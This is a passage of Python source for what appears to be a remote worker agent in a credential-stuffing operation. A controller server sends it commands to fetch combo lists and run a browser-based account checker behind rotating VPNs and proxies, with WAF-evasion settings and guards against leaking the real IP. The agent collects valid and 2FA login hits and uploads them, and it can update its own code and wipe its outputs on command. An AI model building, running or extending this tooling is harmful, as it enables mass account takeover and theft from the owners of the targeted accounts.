                os.chmod(tmp, 0o600)
            os.replace(tmp, target)
        finally:
            if os.path.exists(tmp):
                with contextlib.suppress(OSError):
                    os.unlink(tmp)

    def apply_new_induk(self, new_url: str, reconnect_now: bool = True) -> bool:
        clean = self._is_valid_http_url(new_url)
        if not clean:
            return False
        self.induk_url = clean
        os.environ["INDUK_URL"] = clean
        self._persist_env_var("INDUK_URL", clean)
        if os.name != "nt" and sys.platform.startswith("linux"):
            self._ensure_linux_bypass_route(clean)
        if reconnect_now:
            self._reconnect_needed = True
        else:
            self._pending_reconnect = True
        return True

    def apply_new_ufasproxy(self, new_url: str, new_token: str = "") -> bool:
        clean = self._is_valid_http_url(new_url) if new_url else ""
        tok_clean = str(new_token or "").strip()
        if new_url and not clean:
            return False
        if not clean and not tok_clean:
            return False
        tok_env = os.path.join(self.work_dir, "token.env") if self.work_dir else ""
        if clean:
            self.ufasproxy_url = clean
            os.environ["UFASPROXY_URL"] = clean
            self._persist_env_var("UFASPROXY_URL", clean)
            if tok_env and os.path.isfile(tok_env):
                self._persist_env_var("UFASPROXY_URL", clean, path=tok_env)
            if os.name != "nt" and sys.platform.startswith("linux"):
                self._ensure_linux_bypass_route(clean)
        if tok_clean:
            self.ufasproxy_token = tok_clean
            os.environ["UFASPROXY_TOKEN"] = tok_clean
            self._persist_env_var("UFASPROXY_TOKEN", tok_clean)
            if tok_env and os.path.isfile(tok_env):
                self._persist_env_var("UFASPROXY_TOKEN", tok_clean, path=tok_env)
        return True

    @staticmethod
    def _ensure_linux_bypass_route(url: str) -> None:
        try:
            import socket

            host = urllib.parse.urlparse(url).hostname or ""
            if not host:
                return
            infos = socket.getaddrinfo(host, None, socket.AF_INET, socket.SOCK_STREAM)
            ip_addr = infos[0][4][0] if infos else ""
            ip_bin = shutil.which("ip") or ("/sbin/ip" if os.path.isfile("/sbin/ip") else "")
            if not ip_bin or not ip_addr:
                return
            rt = subprocess.run([ip_bin, "-4", "route", "show", "default"], capture_output=True, text=True, timeout=3)
            for ln in rt.stdout.splitlines():
                parts = ln.split()
                if parts and parts[0] == "default" and "dev" in parts:
                    dev = parts[parts.index("dev") + 1]
                    if dev.startswith(("tun", "tap")):
                        continue
                    gw = parts[parts.index("via") + 1] if "via" in parts else ""
                    cmd = [ip_bin, "route", "replace", f"{ip_addr}/32"] + (["via", gw] if gw else []) + ["dev", dev]
                    subprocess.run(cmd, capture_output=True, timeout=3)
                    break
        except Exception:
            pass

    def resolve_pointer_config(self, pointer_url: str) -> dict[str, str]:
        if not pointer_url:
            return {}
        if time.monotonic() < getattr(self, "_pointer_fail_until", 0.0):
            return {}
        try:
            sp = urllib.parse.urlsplit(pointer_url)
            if sp.scheme.lower() != "https" and (sp.hostname or "").lower() not in ("127.0.0.1", "localhost", "::1"):
                return {}
            req = urllib.request.Request(
                pointer_url,
                headers={"User-Agent": "ufasproxy-agent/1.0", "Cache-Control": "no-cache"},
            )
            with urllib.request.urlopen(req, timeout=4) as r:
                raw_p = r.read(256 * 1024 + 1)
                if len(raw_p) > 256 * 1024:
                    return {}
                data = json.loads(raw_p.decode("utf-8-sig"))
            out: dict[str, str] = {}
            for k in ("induk_url", "ufasproxy_url"):
                clean = self._is_valid_http_url(str(data.get(k) or ""))
                if clean:
                    out[k] = clean
            self._pointer_fail_until = 0.0
            return out
        except Exception:
            self._pointer_fail_until = time.monotonic() + 120.0
            return {}

    def resolve_pointer_url(self, pointer_url: str) -> str | None:
        return self.resolve_pointer_config(pointer_url).get("induk_url") or None

    def read_host_metrics(self) -> dict:
        _, ram_pct = _read_mem_mb()
        cpu_pct = 0.0
        if os.name == "nt":
            try:
                import ctypes
                from ctypes import wintypes

                idle_ft, kern_ft, user_ft = wintypes.FILETIME(), wintypes.FILETIME(), wintypes.FILETIME()
                if ctypes.windll.kernel32.GetSystemTimes(ctypes.byref(idle_ft), ctypes.byref(kern_ft), ctypes.byref(user_ft)):
                    to_int = lambda ft: (ft.dwHighDateTime << 32) | ft.dwLowDateTime
                    idle = to_int(idle_ft)
                    total = to_int(kern_ft) + to_int(user_ft)
                    if self._prev_cpu is not None:
                        pi, pt = self._prev_cpu
                        dt = max(1, total - pt)
                        cpu_pct = round((1.0 - max(0, idle - pi) / dt) * 100.0, 1)
                    self._prev_cpu = (idle, total)
            except Exception:
                pass
        elif os.path.isfile("/proc/stat"):
            try:
                ln = open("/proc/stat", "r", encoding="utf-8").readline().split()
                vals = [int(x) for x in ln[1:8]]
                idle = vals[3] + (vals[4] if len(vals) > 4 else 0)
                total = sum(vals)
                if self._prev_cpu is not None:
                    pi, pt = self._prev_cpu
                    dt = max(1, total - pt)
                    cpu_pct = round((1.0 - (idle - pi) / dt) * 100.0, 1)
                self._prev_cpu = (idle, total)
            except Exception:
                pass
        return {"cpu_pct": max(0.0, min(100.0, cpu_pct)), "ram_pct": ram_pct}

    @staticmethod
    def tail_new_hits(output_dir: str, offsets: dict[str, int]) -> tuple[dict[str, list[str]], dict[str, int]]:
        batches = {"VALID": [], "OTP": []}
        next_offsets = dict(offsets)
        mapping = (("VALID", "hit_valid.txt"), ("OTP", "hit_2fa.txt"))
        for htype, fname in mapping:
            fp = os.path.join(output_dir, fname)
            if not os.path.isfile(fp):
                if fname in next_offsets:
                    next_offsets[fname] = 0
                continue
            off = int(offsets.get(fname, 0))
            size = os.path.getsize(fp)
            if size < off:
                off = 0
                next_offsets[fname] = 0
            if size <= off:
                continue
            with open(fp, "rb") as f:
                f.seek(off)
                chunk = f.read()
            last_nl = chunk.rfind(b"\n")
            if last_nl == -1:
                continue
            complete = chunk[: last_nl + 1]
            next_offsets[fname] = off + len(complete)
            lines = [ln.strip() for ln in complete.decode("utf-8", errors="ignore").splitlines() if ln.strip()]
            batches[htype] = lines
        return batches, next_offsets

    def _http_request(self, method: str, path_or_url: str, body: dict | None = None, timeout: float = 15.0) -> bytes:
        data = json.dumps(body).encode("utf-8") if body is not None else None
        ctype = "application/json" if body is not None else ""
        return self._http_request_raw(method, path_or_url, data=data, content_type=ctype, timeout=timeout)

    def _http_request_raw(
        self, method: str, path_or_url: str, data: bytes | None = None, content_type: str = "", timeout: float = 15.0, max_bytes: int = 50 * 1024 * 1024
    ) -> bytes:
        is_abs = path_or_url.startswith(("http://", "https://"))
        url = path_or_url if is_abs else f"{self.induk_url}{path_or_url}"
        u_sp = urllib.parse.urlsplit(url)
        b_sp = urllib.parse.urlsplit(self.induk_url)
        same_origin = (not is_abs) or (
            u_sp.scheme.lower() == b_sp.scheme.lower() and u_sp.netloc.lower() == b_sp.netloc.lower()
        )
        headers: dict[str, str] = {"User-Agent": "ufasproxy-agent/1.0"}
        if same_origin:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type

        class _SameOriginRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, req, fp, code, msg, headers, newurl):
                nsp = urllib.parse.urlsplit(newurl)
                if nsp.scheme.lower() != u_sp.scheme.lower() or nsp.netloc.lower() != u_sp.netloc.lower():
                    return None
                return super().redirect_request(req, fp, code, msg, headers, newurl)

        opener = urllib.request.build_opener(_SameOriginRedirect())
        last_exc: Exception | None = None
        for attempt in range(3):
            req = urllib.request.Request(url, data=data, headers=headers, method=method)
            try:
                with opener.open(req, timeout=timeout) as resp:
                    raw_b = resp.read(max_bytes + 1)
                    if len(raw_b) > max_bytes:
                        raise ValueError("HTTP response exceeded size limit")
                    return raw_b
            except urllib.error.HTTPError as exc:
                if exc.code < 500 or attempt == 2:
                    raise
                last_exc = exc
            except (urllib.error.URLError, TimeoutError, OSError) as exc:
                if attempt == 2:
                    raise
                last_exc = exc
            time.sleep(1.5)
        raise last_exc  # pragma: no cover

    def _stop_checker_proc(self) -> None:
        with self._job_lock:
            proc = self.proc
            job = dict(self.active_job) if self.active_job else {}
            self.proc = None
        pid = proc.pid if proc is not None else int(job.get("pid") or 0)
        pgid = int(job.get("pgid") or 0)
        cmd_marker = str(job.get("cmd_marker") or "")
        if os.name != "nt" and pid and hasattr(os, "getpgid") and _is_checker_pid_alive(pid, cmd_marker):
            with contextlib.suppress(Exception):
                pgid = os.getpgid(pid)
        sent_pg_sigterm = False
        if os.name != "nt" and pid and pgid == pid and hasattr(os, "killpg") and pgid != os.getpgrp() and _is_checker_pid_alive(pid, cmd_marker):
            with contextlib.suppress(ProcessLookupError, PermissionError, OSError):
                os.killpg(pgid, signal.SIGTERM)
                sent_pg_sigterm = True
        if pid and not sent_pg_sigterm and _is_checker_pid_alive(pid, cmd_marker):
            if os.name == "nt":
                if proc is None or proc.poll() is None:
                    with contextlib.suppress(Exception):
                        os.kill(pid, getattr(signal, "CTRL_BREAK_EVENT", signal.SIGTERM))
            else:
                with contextlib.suppress(Exception):
                    os.kill(pid, signal.SIGTERM)
        force_killed = False
        if pid and _is_checker_pid_alive(pid, cmd_marker):
            deadline = time.monotonic() + 8.5
            while time.monotonic() < deadline and _is_checker_pid_alive(pid, cmd_marker):
                time.sleep(0.2)
            if _is_checker_pid_alive(pid, cmd_marker):
                force_killed = True
                if os.name == "nt":
                    with contextlib.suppress(Exception):
                        subprocess.run(["taskkill", "/F", "/T", "/PID", str(pid)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=5)
                else:
                    with contextlib.suppress(Exception):
                        os.kill(pid, getattr(signal, "SIGKILL", signal.SIGTERM))
        if os.name != "nt" and pid and sent_pg_sigterm and pgid == pid and hasattr(os, "killpg") and pgid != os.getpgrp():
            with contextlib.suppress(ProcessLookupError, PermissionError, OSError):
                os.killpg(pgid, getattr(signal, "SIGKILL", signal.SIGTERM))
        if proc is not None:
            with contextlib.suppress(Exception):
                proc.wait(timeout=1.0)
        elif pid and os.name != "nt":
            with contextlib.suppress(ChildProcessError, OSError):
                os.waitpid(pid, os.WNOHANG)
        if force_killed:
            self._release_broker_leases_best_effort()

    def _sync_vpn_bundle(self) -> str:
        raw = self._http_request("GET", f"/api/v1/agent/vpn-bundle/{self.vps_id}", timeout=30.0)
        dest = os.path.join(self.work_dir, "vpns_assigned")
        staging = os.path.join(self.work_dir, "vpns_staging")
        shutil.rmtree(staging, ignore_errors=True)
        os.makedirs(staging, exist_ok=True)
        with tarfile.open(fileobj=io.BytesIO(raw), mode="r:gz") as tf:
            safe_members: list[tarfile.TarInfo] = []
            for member in tf.getmembers():
                norm = os.path.normpath(member.name)
                if norm.startswith("..") or os.path.isabs(norm) or norm == ".":
                    continue
                if not (member.isreg() or member.isdir()):
                    continue
                member.mode &= 0o777
                safe_members.append(member)
            tf.extractall(staging, members=safe_members)
        backup = os.path.join(self.work_dir, f"vpns_assigned_old_{os.getpid()}")
        shutil.rmtree(backup, ignore_errors=True)
        if os.path.exists(dest):
            os.replace(dest, backup)
        if os.name != "nt":
            with contextlib.suppress(OSError):
                os.chmod(staging, 0o700)
        try:
            os.replace(staging, dest)
        except Exception:
            if os.path.exists(backup) and not os.path.exists(dest):
                os.replace(backup, dest)
            raise
        shutil.rmtree(backup, ignore_errors=True)
        return dest

    def _build_checker_cmd(self, combo_path: str, out_dir: str, status_json: str, rotate_trig: str, payload: dict) -> list[str]:
        py_bin = self._resolve_checker_python()
        raw_args = [str(a) for a in (payload.get("args") or [])]
        _bool_ok = {
            "--two-tab", "--no-two-tab", "--skip-ovpn-test", "--retest-ovpn",
            "--no-vpn-ip-check", "--no-proxy", "--allow-direct", "--headless",
            "--no-headless", "--debug", "--ascii",
        }
        _val_ok = {
            "-w", "--workers", "--tabs", "--browsers", "--vpn-ovpn-dir", "--vpn-api-url",
            "--vpn-waf-threshold", "--waf-cooldown", "--vpn-rotate-every", "--vpn-wait", "--proxy-file",
        }
        args: list[str] = []
        expect_val = ""
        for tok in raw_args:
            s = tok.strip()
            if not s or any(c in s for c in ";|&$`\r\n\x00"):
                raise ValueError(f"Disallowed character in checker arg: {s!r}")
            if expect_val:
                if s.startswith("-"):
                    raise ValueError(f"{expect_val} missing value")
                args.append(s)
                expect_val = ""
                continue
            flag, has_eq, val = s.partition("=")
            if flag in _bool_ok and not has_eq:
                args.append(flag)
            elif flag in _val_ok:
                if has_eq:
                    if not val or val.startswith("-"):
                        raise ValueError(f"Invalid value for {flag}")
                    args.append(s)
                else:
                    args.append(flag)
                    expect_val = flag
            else:
                raise ValueError(f"Disallowed checker flag: {flag}")
        if expect_val:
            raise ValueError(f"{expect_val} missing value")
        if not any(a in ("--workers", "-w") or a.startswith(("--workers=", "-w=")) for a in args):
            args.extend(["--workers", "auto"])
        has_net_flag = any(
            a == f or a.startswith(f + "=")
            for a in args
            for f in ("--vpn-ovpn-dir", "--vpn-api-url", "--proxy-file", "--vpn-cmd", "--vpn-wait", "--no-proxy")
        )
        if any(a == "--no-proxy" for a in args) and "--allow-direct" not in args:
            raise ValueError("--no-proxy refused without --allow-direct (prevents real IP leak)")
        vpns_dir = os.path.join(self.work_dir, "vpns_assigned")
        has_local_ovpn_files = False
        if os.path.isdir(vpns_dir) and not os.path.islink(vpns_dir):
            for _root, _dirs, _files in os.walk(vpns_dir):
                _dirs[:] = [d for d in _dirs if not os.path.islink(os.path.join(_root, d))]
                if any(fn.lower().endswith(".ovpn") and not os.path.islink(os.path.join(_root, fn)) for fn in _files):
                    has_local_ovpn_files = True
                    break
        use_local_ovpn = any(a == "--vpn-ovpn-dir" or a.startswith("--vpn-ovpn-dir=") for a in args)
        if not has_net_flag:
            if payload.get("sync_vpn") or (has_local_ovpn_files and not self.ufasproxy_url):
                args.extend(["--vpn-ovpn-dir", vpns_dir])
                use_local_ovpn = True
            elif self.ufasproxy_url:
                args.extend(["--vpn-api-url", self.ufasproxy_url])
            else:
                raise ValueError("No VPN/proxy gateway configured for worker (refusing direct IP mode)")
        cmd = [
            py_bin,
            os.path.join(self.work_dir, "old_browser_vpn.py"),
            combo_path,
            "--no-prompt",
            "--out",
            out_dir,
            "--status-json",
            status_json,
            "--rotate-trigger",
            rotate_trig,
        ]
        induk_host = urllib.parse.urlparse(self.induk_url).hostname or ""
        if induk_host and use_local_ovpn:
            cmd.extend(["--induk-host", induk_host])
        cmd.extend(args)
        return cmd

    def _merge_legacy_outputs(self, out_name: str, out_dir: str) -> None:
        base_out = os.path.join(self.work_dir, "output")
        if not os.path.isdir(base_out):
            return
        pat = re.compile(rf"^{re.escape(out_name)}_\d+_[0-9a-f]+\Z")
        for dname in sorted(os.listdir(base_out)):
            if not pat.match(dname):
                continue
            src_dir = os.path.join(base_out, dname)
            if not os.path.isdir(src_dir) or os.path.islink(src_dir) or os.path.abspath(src_dir) == os.path.abspath(out_dir):
                continue
            for root, _dirs, files in os.walk(src_dir):
                rel_root = os.path.relpath(root, src_dir)
                for fn in files:
                    src_f = os.path.join(root, fn)
                    if os.path.islink(src_f):
                        continue
                    dst_f = os.path.join(out_dir, fn) if rel_root == "." else os.path.join(out_dir, rel_root, fn)
                    os.makedirs(os.path.dirname(dst_f), exist_ok=True)
                    if not os.path.exists(dst_f):
                        shutil.move(src_f, dst_f)
                        continue
                    with open(src_f, encoding="utf-8", errors="ignore") as sfh:
                        src_txt = sfh.read()
                    with open(dst_f, encoding="utf-8", errors="ignore") as dfh:
                        dst_txt = dfh.read()
                    if fn.startswith("full_info"):
                        sep = "\n\n" + ("-" * 60) + "\n\n"
                        card_split = re.compile(r"(?m)^-{20,}[ \t]*$")
                        d_cards = [c.strip() for c in card_split.split(dst_txt.replace("\r\n", "\n")) if c.strip()]
                        seen_c = set(d_cards)
                        added = False
                        for c in [b.strip() for b in card_split.split(src_txt.replace("\r\n", "\n")) if b.strip()]:
                            if c not in seen_c:
                                seen_c.add(c)
                                d_cards.append(c)
                                added = True
                        if added:
                            with open(dst_f, "w", encoding="utf-8") as fh:
                                fh.write(sep.join(d_cards) + f"\n\n{'-' * 60}\n")
                    else:
                        d_lines = [ln for ln in dst_txt.splitlines() if ln.strip()]
                        seen_l = set(d_lines)
                        add_l = [ln for ln in src_txt.splitlines() if ln.strip() and ln not in seen_l and not seen_l.add(ln)]
                        if add_l:
                            with open(dst_f, "a", encoding="utf-8") as fh:
                                if dst_txt and not dst_txt.endswith("\n"):
                                    fh.write("\n")
                                fh.write("\n".join(add_l) + "\n")
            shutil.rmtree(src_dir, ignore_errors=True)

    def _start_checker(self, payload: dict, upload_prev: bool = True, auto_resumes: int = 0) -> str:
        with contextlib.suppress(Exception):
            if os.name == "nt":
                self._ensure_win_chrome_deps()
            else:
                self._ensure_linux_chrome_deps()
        self._dead_crash_logs = []
        raw_jid = str(payload.get("job_id") or f"job_{int(time.time())}").strip()
        if not _SAFE_ID_RE.match(raw_jid) or ".." in raw_jid:
            raise ValueError(f"Invalid job_id: {raw_jid!r}")
        job_id = raw_jid
        job_dir = os.path.join(self.state_dir, "jobs", job_id)
        cached_combo_path = os.path.join(job_dir, "combo.txt")
        local_combo = str(payload.get("local_combo_path") or "").strip()
        combo_url = str(payload.get("combo_url") or "")
        combo_raw: bytes | None = None
        if not upload_prev and os.path.isfile(cached_combo_path) and os.path.getsize(cached_combo_path) > 0:
            combo_raw = None  # Reuse existing combo.txt cleanly on RESTART without HTTP fetch
        elif local_combo and not combo_url:
            norm_lc = local_combo.replace("\\", "/")
            if ".." in norm_lc.split("/"):
                raise ValueError(f"Unsafe local_combo_path: {local_combo!r}")
            cand = local_combo if os.path.isabs(local_combo) else os.path.join(self.work_dir, local_combo)
            real_work = os.path.realpath(self.work_dir)
            real_cand = os.path.realpath(cand)
            try:
                within_work = os.path.commonpath([real_work, real_cand]) == real_work
            except ValueError:
                within_work = False
            if os.path.islink(cand) or not within_work:
                raise ValueError(f"local_combo_path escapes work_dir: {local_combo!r}")
            if not os.path.isfile(real_cand):
                raise FileNotFoundError(f"Local input file not found on VPS: {cand}")
            combo_raw = open(real_cand, "rb").read()
        else:
            try:
                combo_raw = self._http_request("GET", combo_url or f"/api/v1/agent/combo/{job_id}/{self.vps_id}", timeout=30.0)
            except Exception:
                if os.path.isfile(cached_combo_path) and os.path.getsize(cached_combo_path) > 0:
                    combo_raw = None
                else:
                    raise
        with self._job_lock:
            had_prev = bool(self.active_job)
            prev_offsets = dict((self.active_job or {}).get("offsets") or {})
            prev_life = int((self.active_job or {}).get("lifetime_resumes") or 0)
            if had_prev and upload_prev:
                self.active_job["stop_requested"] = True
                self.save_active_job(self.active_job)
        if had_prev:
            self._stop_checker_proc()
            self._safe_flush_hits()
            if upload_prev:
                self._safe_upload_finished_output(force=True)
                with self._job_lock:
                    self.save_active_job(None)
        # Perform potentially slow network/filesystem sync outside _job_lock so build_telemetry() never stalls.
        raw_out = str(payload.get("output_name") or "").strip()
        out_name = raw_out if (raw_out and _SAFE_ID_RE.match(raw_out) and ".." not in raw_out) else job_id
        out_dir = os.path.join(self.work_dir, "output", out_name)
        os.makedirs(job_dir, exist_ok=True)
        os.makedirs(out_dir, exist_ok=True)
        if raw_out and out_name == raw_out:
            self._merge_legacy_outputs(out_name, out_dir)
        if payload.get("sync_vpn"):
            self._sync_vpn_bundle()
        with self._job_lock:
            if upload_prev or not prev_offsets:
                init_offsets = {
                    fn: os.path.getsize(os.path.join(out_dir, fn))
                    for fn in ("hit_valid.txt", "hit_2fa.txt")
                    if os.path.isfile(os.path.join(out_dir, fn))
                }
            else:
                init_offsets = prev_offsets
            combo_path = cached_combo_path
            if combo_raw is not None:
                with open(combo_path, "wb") as f:
                    f.write(combo_raw)

            status_json = os.path.join(job_dir, "status.json")
            self._clear_status_exit_reason(status_json)
            rotate_trig = os.path.join(job_dir, "rotate.trig")
            cmd = self._build_checker_cmd(combo_path, out_dir, status_json, rotate_trig, payload)

            log_fp = open(os.path.join(job_dir, "checker.log"), "a", encoding="utf-8")
            try:
                proc_env = {
                    **os.environ,
                    "INDUK_VPS_ID": self.vps_id,
                    "PYTHONUNBUFFERED": "1",
                    **({"INDUK_URL": self.induk_url} if self.induk_url else {}),
                    **({"AGENT_TOKEN": self.token} if self.token else {}),
                    **({"UFASPROXY_URL": self.ufasproxy_url} if self.ufasproxy_url else {}),
                    **({"UFASPROXY_TOKEN": self.ufasproxy_token} if self.ufasproxy_token else {}),
                }
                self.proc = subprocess.Popen(
                    cmd,
                    cwd=self.work_dir,
                    stdout=log_fp,
                    stderr=subprocess.STDOUT,
                    env=proc_env,
                    start_new_session=(os.name != "nt"),
                    creationflags=(getattr(subprocess, "CREATE_NEW_PROCESS_GROUP", 0) if os.name == "nt" else 0),
                )
            finally:
                log_fp.close()
            if payload.get("job_id"):
                with contextlib.suppress(OSError):
                    tmp_lp = f"{self.last_payload_path}.tmp"
                    with open(tmp_lp, "w", encoding="utf-8") as lpf:
                        json.dump(payload, lpf)
                    os.replace(tmp_lp, self.last_payload_path)
            pgid = 0
            if os.name != "nt" and hasattr(os, "getpgid"):
                with contextlib.suppress(Exception):
                    pgid = os.getpgid(self.proc.pid)
            self.save_active_job(
                {
                    "pid": self.proc.pid,
                    "pgid": pgid,
                    "cmd_marker": "old_browser_vpn.py" if any("old_browser_vpn.py" in str(a) for a in cmd) else "",
                    "job_id": job_id,
                    "output_dir": out_dir,
                    "status_json": status_json,
                    "rotate_trigger": rotate_trig,
                    "offsets": init_offsets,
                    "payload": payload,
                    "auto_resumes": int(auto_resumes),
                    "lifetime_resumes": max(int(auto_resumes), prev_life if not upload_prev else 0),
                    "started_at": time.time(),
                }
            )
            return f"started pid={self.proc.pid}"

    def execute_command(self, cmd: dict) -> tuple[bool, str]:
        ctype = str(cmd.get("type") or "").upper()
        payload = cmd.get("payload") or {}
        try:
            if ctype == "START":
                with self._lifecycle_lock:
                    return True, self._start_checker(payload)
            if ctype == "STOP":
                with self._lifecycle_lock:
                    with self._job_lock:
                        had_job = bool(self.active_job)
                        if self.active_job:
                            self.active_job["stop_requested"] = True
                            self.save_active_job(self.active_job)
                    self._stop_checker_proc()
                    if had_job:
                        self._release_broker_leases_best_effort()
                    self._safe_flush_hits()
                    up_ok = self._safe_upload_finished_output(force=True)
                    if not up_ok:
                        return False, "stopped process; output upload failed (will retry)"
                    with self._job_lock:
                        self.save_active_job(None)
                return True, "stopped"
            if ctype == "RESTART":
                with self._lifecycle_lock:
                    with self._job_lock:
                        prev_payload = (self.active_job or {}).get("payload") or payload
                        if not prev_payload.get("job_id") and os.path.isfile(self.last_payload_path):
                            with contextlib.suppress(Exception):
                                prev_payload = json.loads(open(self.last_payload_path, encoding="utf-8").read())
                        if not prev_payload.get("job_id"):
                            return False, "no previous job to restart"
                        if self.active_job:
                            self.active_job["stop_requested"] = True
                            self.save_active_job(self.active_job)
                    self._stop_checker_proc()
                    with self._job_lock:
                        if self.active_job:
                            self.active_job["output_uploaded"] = False
                    self._safe_flush_hits()
                    return True, self._start_checker(prev_payload, upload_prev=False)
            if ctype == "ROTATE_VPN":
                with self._job_lock:
                    job = self.active_job
                    pid = int((job or {}).get("pid") or 0)
                    trig = (job or {}).get("rotate_trigger")
                    if not trig or not _is_checker_pid_alive(pid, str((job or {}).get("cmd_marker") or "")):
                        return False, "no active job"
                    open(trig, "w").close()
                return True, "rotate triggered"
            if ctype == "SYNC_VPN":
                with self._lifecycle_lock:
                    with self._job_lock:
                        if self.active_job and _is_checker_pid_alive(
                            int(self.active_job.get("pid") or 0), str(self.active_job.get("cmd_marker") or "")
                        ):
                            return False, "cannot sync vpn while job running"
                    self._sync_vpn_bundle()
                    return True, "vpn synced"
            if ctype == "UPDATE_CODE":
                with self._lifecycle_lock:
                    git_env = {**os.environ, "GIT_TERMINAL_PROMPT": "0"}
                    git_dir = os.path.join(self.work_dir, ".git")
                    bootstrapped_git = False
                    if not os.path.isdir(git_dir):
                        repo_url = str(payload.get("repo_url") or os.environ.get("UFASPROXY_REPO_URL") or "https://github.com/lilvoda/ufasproxy.git").strip()
                        init_rc = subprocess.run(
                            ["git", "-C", self.work_dir, "init", "-q"],
                            capture_output=True, text=True, env=git_env, timeout=10.0,
                        )
                        if init_rc.returncode == 0 and repo_url:
                            subprocess.run(
                                ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "remote", "add", "origin", repo_url],
                                capture_output=True, text=True, env=git_env, timeout=10.0,
                            )
                            bootstrapped_git = True
                    head_before = subprocess.run(
                        ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "rev-parse", "HEAD"],
                        capture_output=True, text=True, env=git_env, timeout=10.0,
                    ).stdout.strip()
                    if bootstrapped_git:
                        rc = subprocess.CompletedProcess(args=[], returncode=1, stdout="", stderr="")
                    else:
                        rc = subprocess.run(
                            ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "pull", "--ff-only"],
                            capture_output=True,
                            text=True,
                            encoding="utf-8",
                            errors="replace",
                            env=git_env,
                            timeout=30.0,
                        )
                    if rc.returncode != 0:
                        rc_f = subprocess.run(
                            ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "fetch", "--prune", "origin"],
                            capture_output=True,
                            text=True,
                            encoding="utf-8",
                            errors="replace",
                            env=git_env,
                            timeout=20.0,
                        )
                        if rc_f.returncode == 0:
                            up_ref = subprocess.run(
                                ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "rev-parse", "--abbrev-ref", "--symbolic-full-name", "@{u}"],
                                capture_output=True, text=True, env=git_env, timeout=10.0,
                            ).stdout.strip()
                            if not up_ref or up_ref == "@{u}":
                                up_ref = "origin/main"
                            if bootstrapped_git:
                                rc = subprocess.run(
                                    ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "checkout", "-f", "-B", "main", up_ref],
                                    capture_output=True,
                                    text=True,
                                    encoding="utf-8",
                                    errors="replace",
                                    env=git_env,
                                    timeout=15.0,
                                )
                                if rc.returncode == 0:
                                    subprocess.run(
                                        ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "branch", "--set-upstream-to", up_ref, "main"],
                                        capture_output=True, text=True, env=git_env, timeout=10.0,
                                    )
                            else:
                                rc = subprocess.run(
                                    ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "reset", "--hard", up_ref],
                                    capture_output=True,
                                    text=True,
                                    encoding="utf-8",
                                    errors="replace",
                                    env=git_env,
                                    timeout=15.0,
                                )
                        elif bootstrapped_git:
                            rc = rc_f
                    if rc.returncode == 0:
                        ver_fp = os.path.join(self.work_dir, ".ufp_version")
                        if os.path.isfile(ver_fp):
                            with contextlib.suppress(OSError):
                                os.remove(ver_fp)
                        head_after = subprocess.run(
                            ["git", "-c", f"safe.directory={self.work_dir}", "-C", self.work_dir, "rev-parse", "HEAD"],
                            capture_output=True, text=True, env=git_env, timeout=10.0,
                        ).stdout.strip()
                        out = (rc.stdout or rc.stderr).strip()[:200]
                        loaded_commit = str((self.agent_version or {}).get("commit") or "").strip()
                        stale_loaded = bool(
                            head_after
                            and loaded_commit
                            and loaded_commit != "unknown"
                            and len(loaded_commit) >= 6
                            and not head_after.startswith(loaded_commit)
                        )
                        changed = bool(head_before and head_after and head_after != head_before) or (
                            not head_before and "already up" not in out.lower() and "up-to-date" not in out.lower()
                        ) or stale_loaded
                        if changed:
                            self._reload_pending = True
                            return True, f"{out or 'Already up to date.'} (reloading)"
                        return True, out or "Already up to date."
                    err_out = "\n".join(p for p in ((rc.stderr or "").strip(), (rc.stdout or "").strip()) if p).strip()[:200]
                    return False, err_out or f"git pull failed (rc={rc.returncode})"
            if ctype == "BENCHMARK":
                b = self.run_benchmark()
                return True, f"workers={b['recommended_workers']}"
            if ctype == "COLLECT_OUTPUTS":
                ok = self.collect_all_outputs_sync(force=True)
                return True, "outputs synced" if ok else "no outputs"
            if ctype == "CLEAR_OUTPUTS":
                mode = str(payload.get("mode") or "all").strip().lower()
                if mode != "all":
                    return False, f"unsupported clear mode {mode}"
                with self._lifecycle_lock:
                    with self._job_lock:
                        if self.active_job:
                            self.active_job["stop_requested"] = True
                            self.save_active_job(self.active_job)
                    self._stop_checker_proc()
                    with self._job_lock:
                        self.save_active_job(None)
                    out_root = os.path.join(self.work_dir, "output")
                    for dpath in (out_root, os.path.join(self.state_dir, "jobs")):
                        if os.path.isdir(dpath):
                            for ent in os.listdir(dpath):
                                ep = os.path.join(dpath, ent)
                                if os.path.isdir(ep) and not os.path.islink(ep):
                                    shutil.rmtree(ep, ignore_errors=True)
                                else:
                                    with contextlib.suppress(OSError):
                                        os.remove(ep)
                    with contextlib.suppress(OSError):
                        os.remove(self.last_payload_path)
                    return True, "all client outputs & state cleared"
            if ctype == "RESTORE_OUTPUTS":
                rurl = str(payload.get("restore_url") or "").strip()
                if not rurl:
                    return False, "missing restore_url"
                with self._lifecycle_lock:
                    with self._job_lock:
                        if self.active_job and _is_checker_pid_alive(
                            int(self.active_job.get("pid") or 0), str(self.active_job.get("cmd_marker") or "")
                        ):
                            return False, "cannot restore outputs while job running"
                    full_restore = bool(payload.get("full_restore"))
                    line_allowed = {"invalid.txt", "hit_2fa.txt", "err.txt", ".done_valid.txt"}
                    if full_restore:
                        line_allowed.add("hit_valid.txt")
                    raw = self._http_request("GET", rurl, timeout=60.0)
                    out_root = os.path.join(self.work_dir, "output")
                    restored_files = 0
                    total_unpacked = 0
                    card_sep = "-" * 60
                    with zipfile.ZipFile(io.BytesIO(raw), "r") as zf:
                        for info in zf.infolist()[:500]:
                            if info.is_dir():
                                continue
                            if ((info.external_attr >> 16) & 0o170000) == 0o120000 or info.file_size > 50 * 1024 * 1024:
                                continue
                            total_unpacked += info.file_size
                            if total_unpacked > 256 * 1024 * 1024:
                                raise ValueError("restore archive exceeds unpacked size limit")
                            norm = info.filename.replace("\\", "/")
                            if ".." in norm.split("/") or "/" not in norm:
                                continue
                            folder, rel = norm.split("/", 1)
                            if not _SAFE_ID_RE.match(folder):
                                continue
                            is_line_file = rel in line_allowed
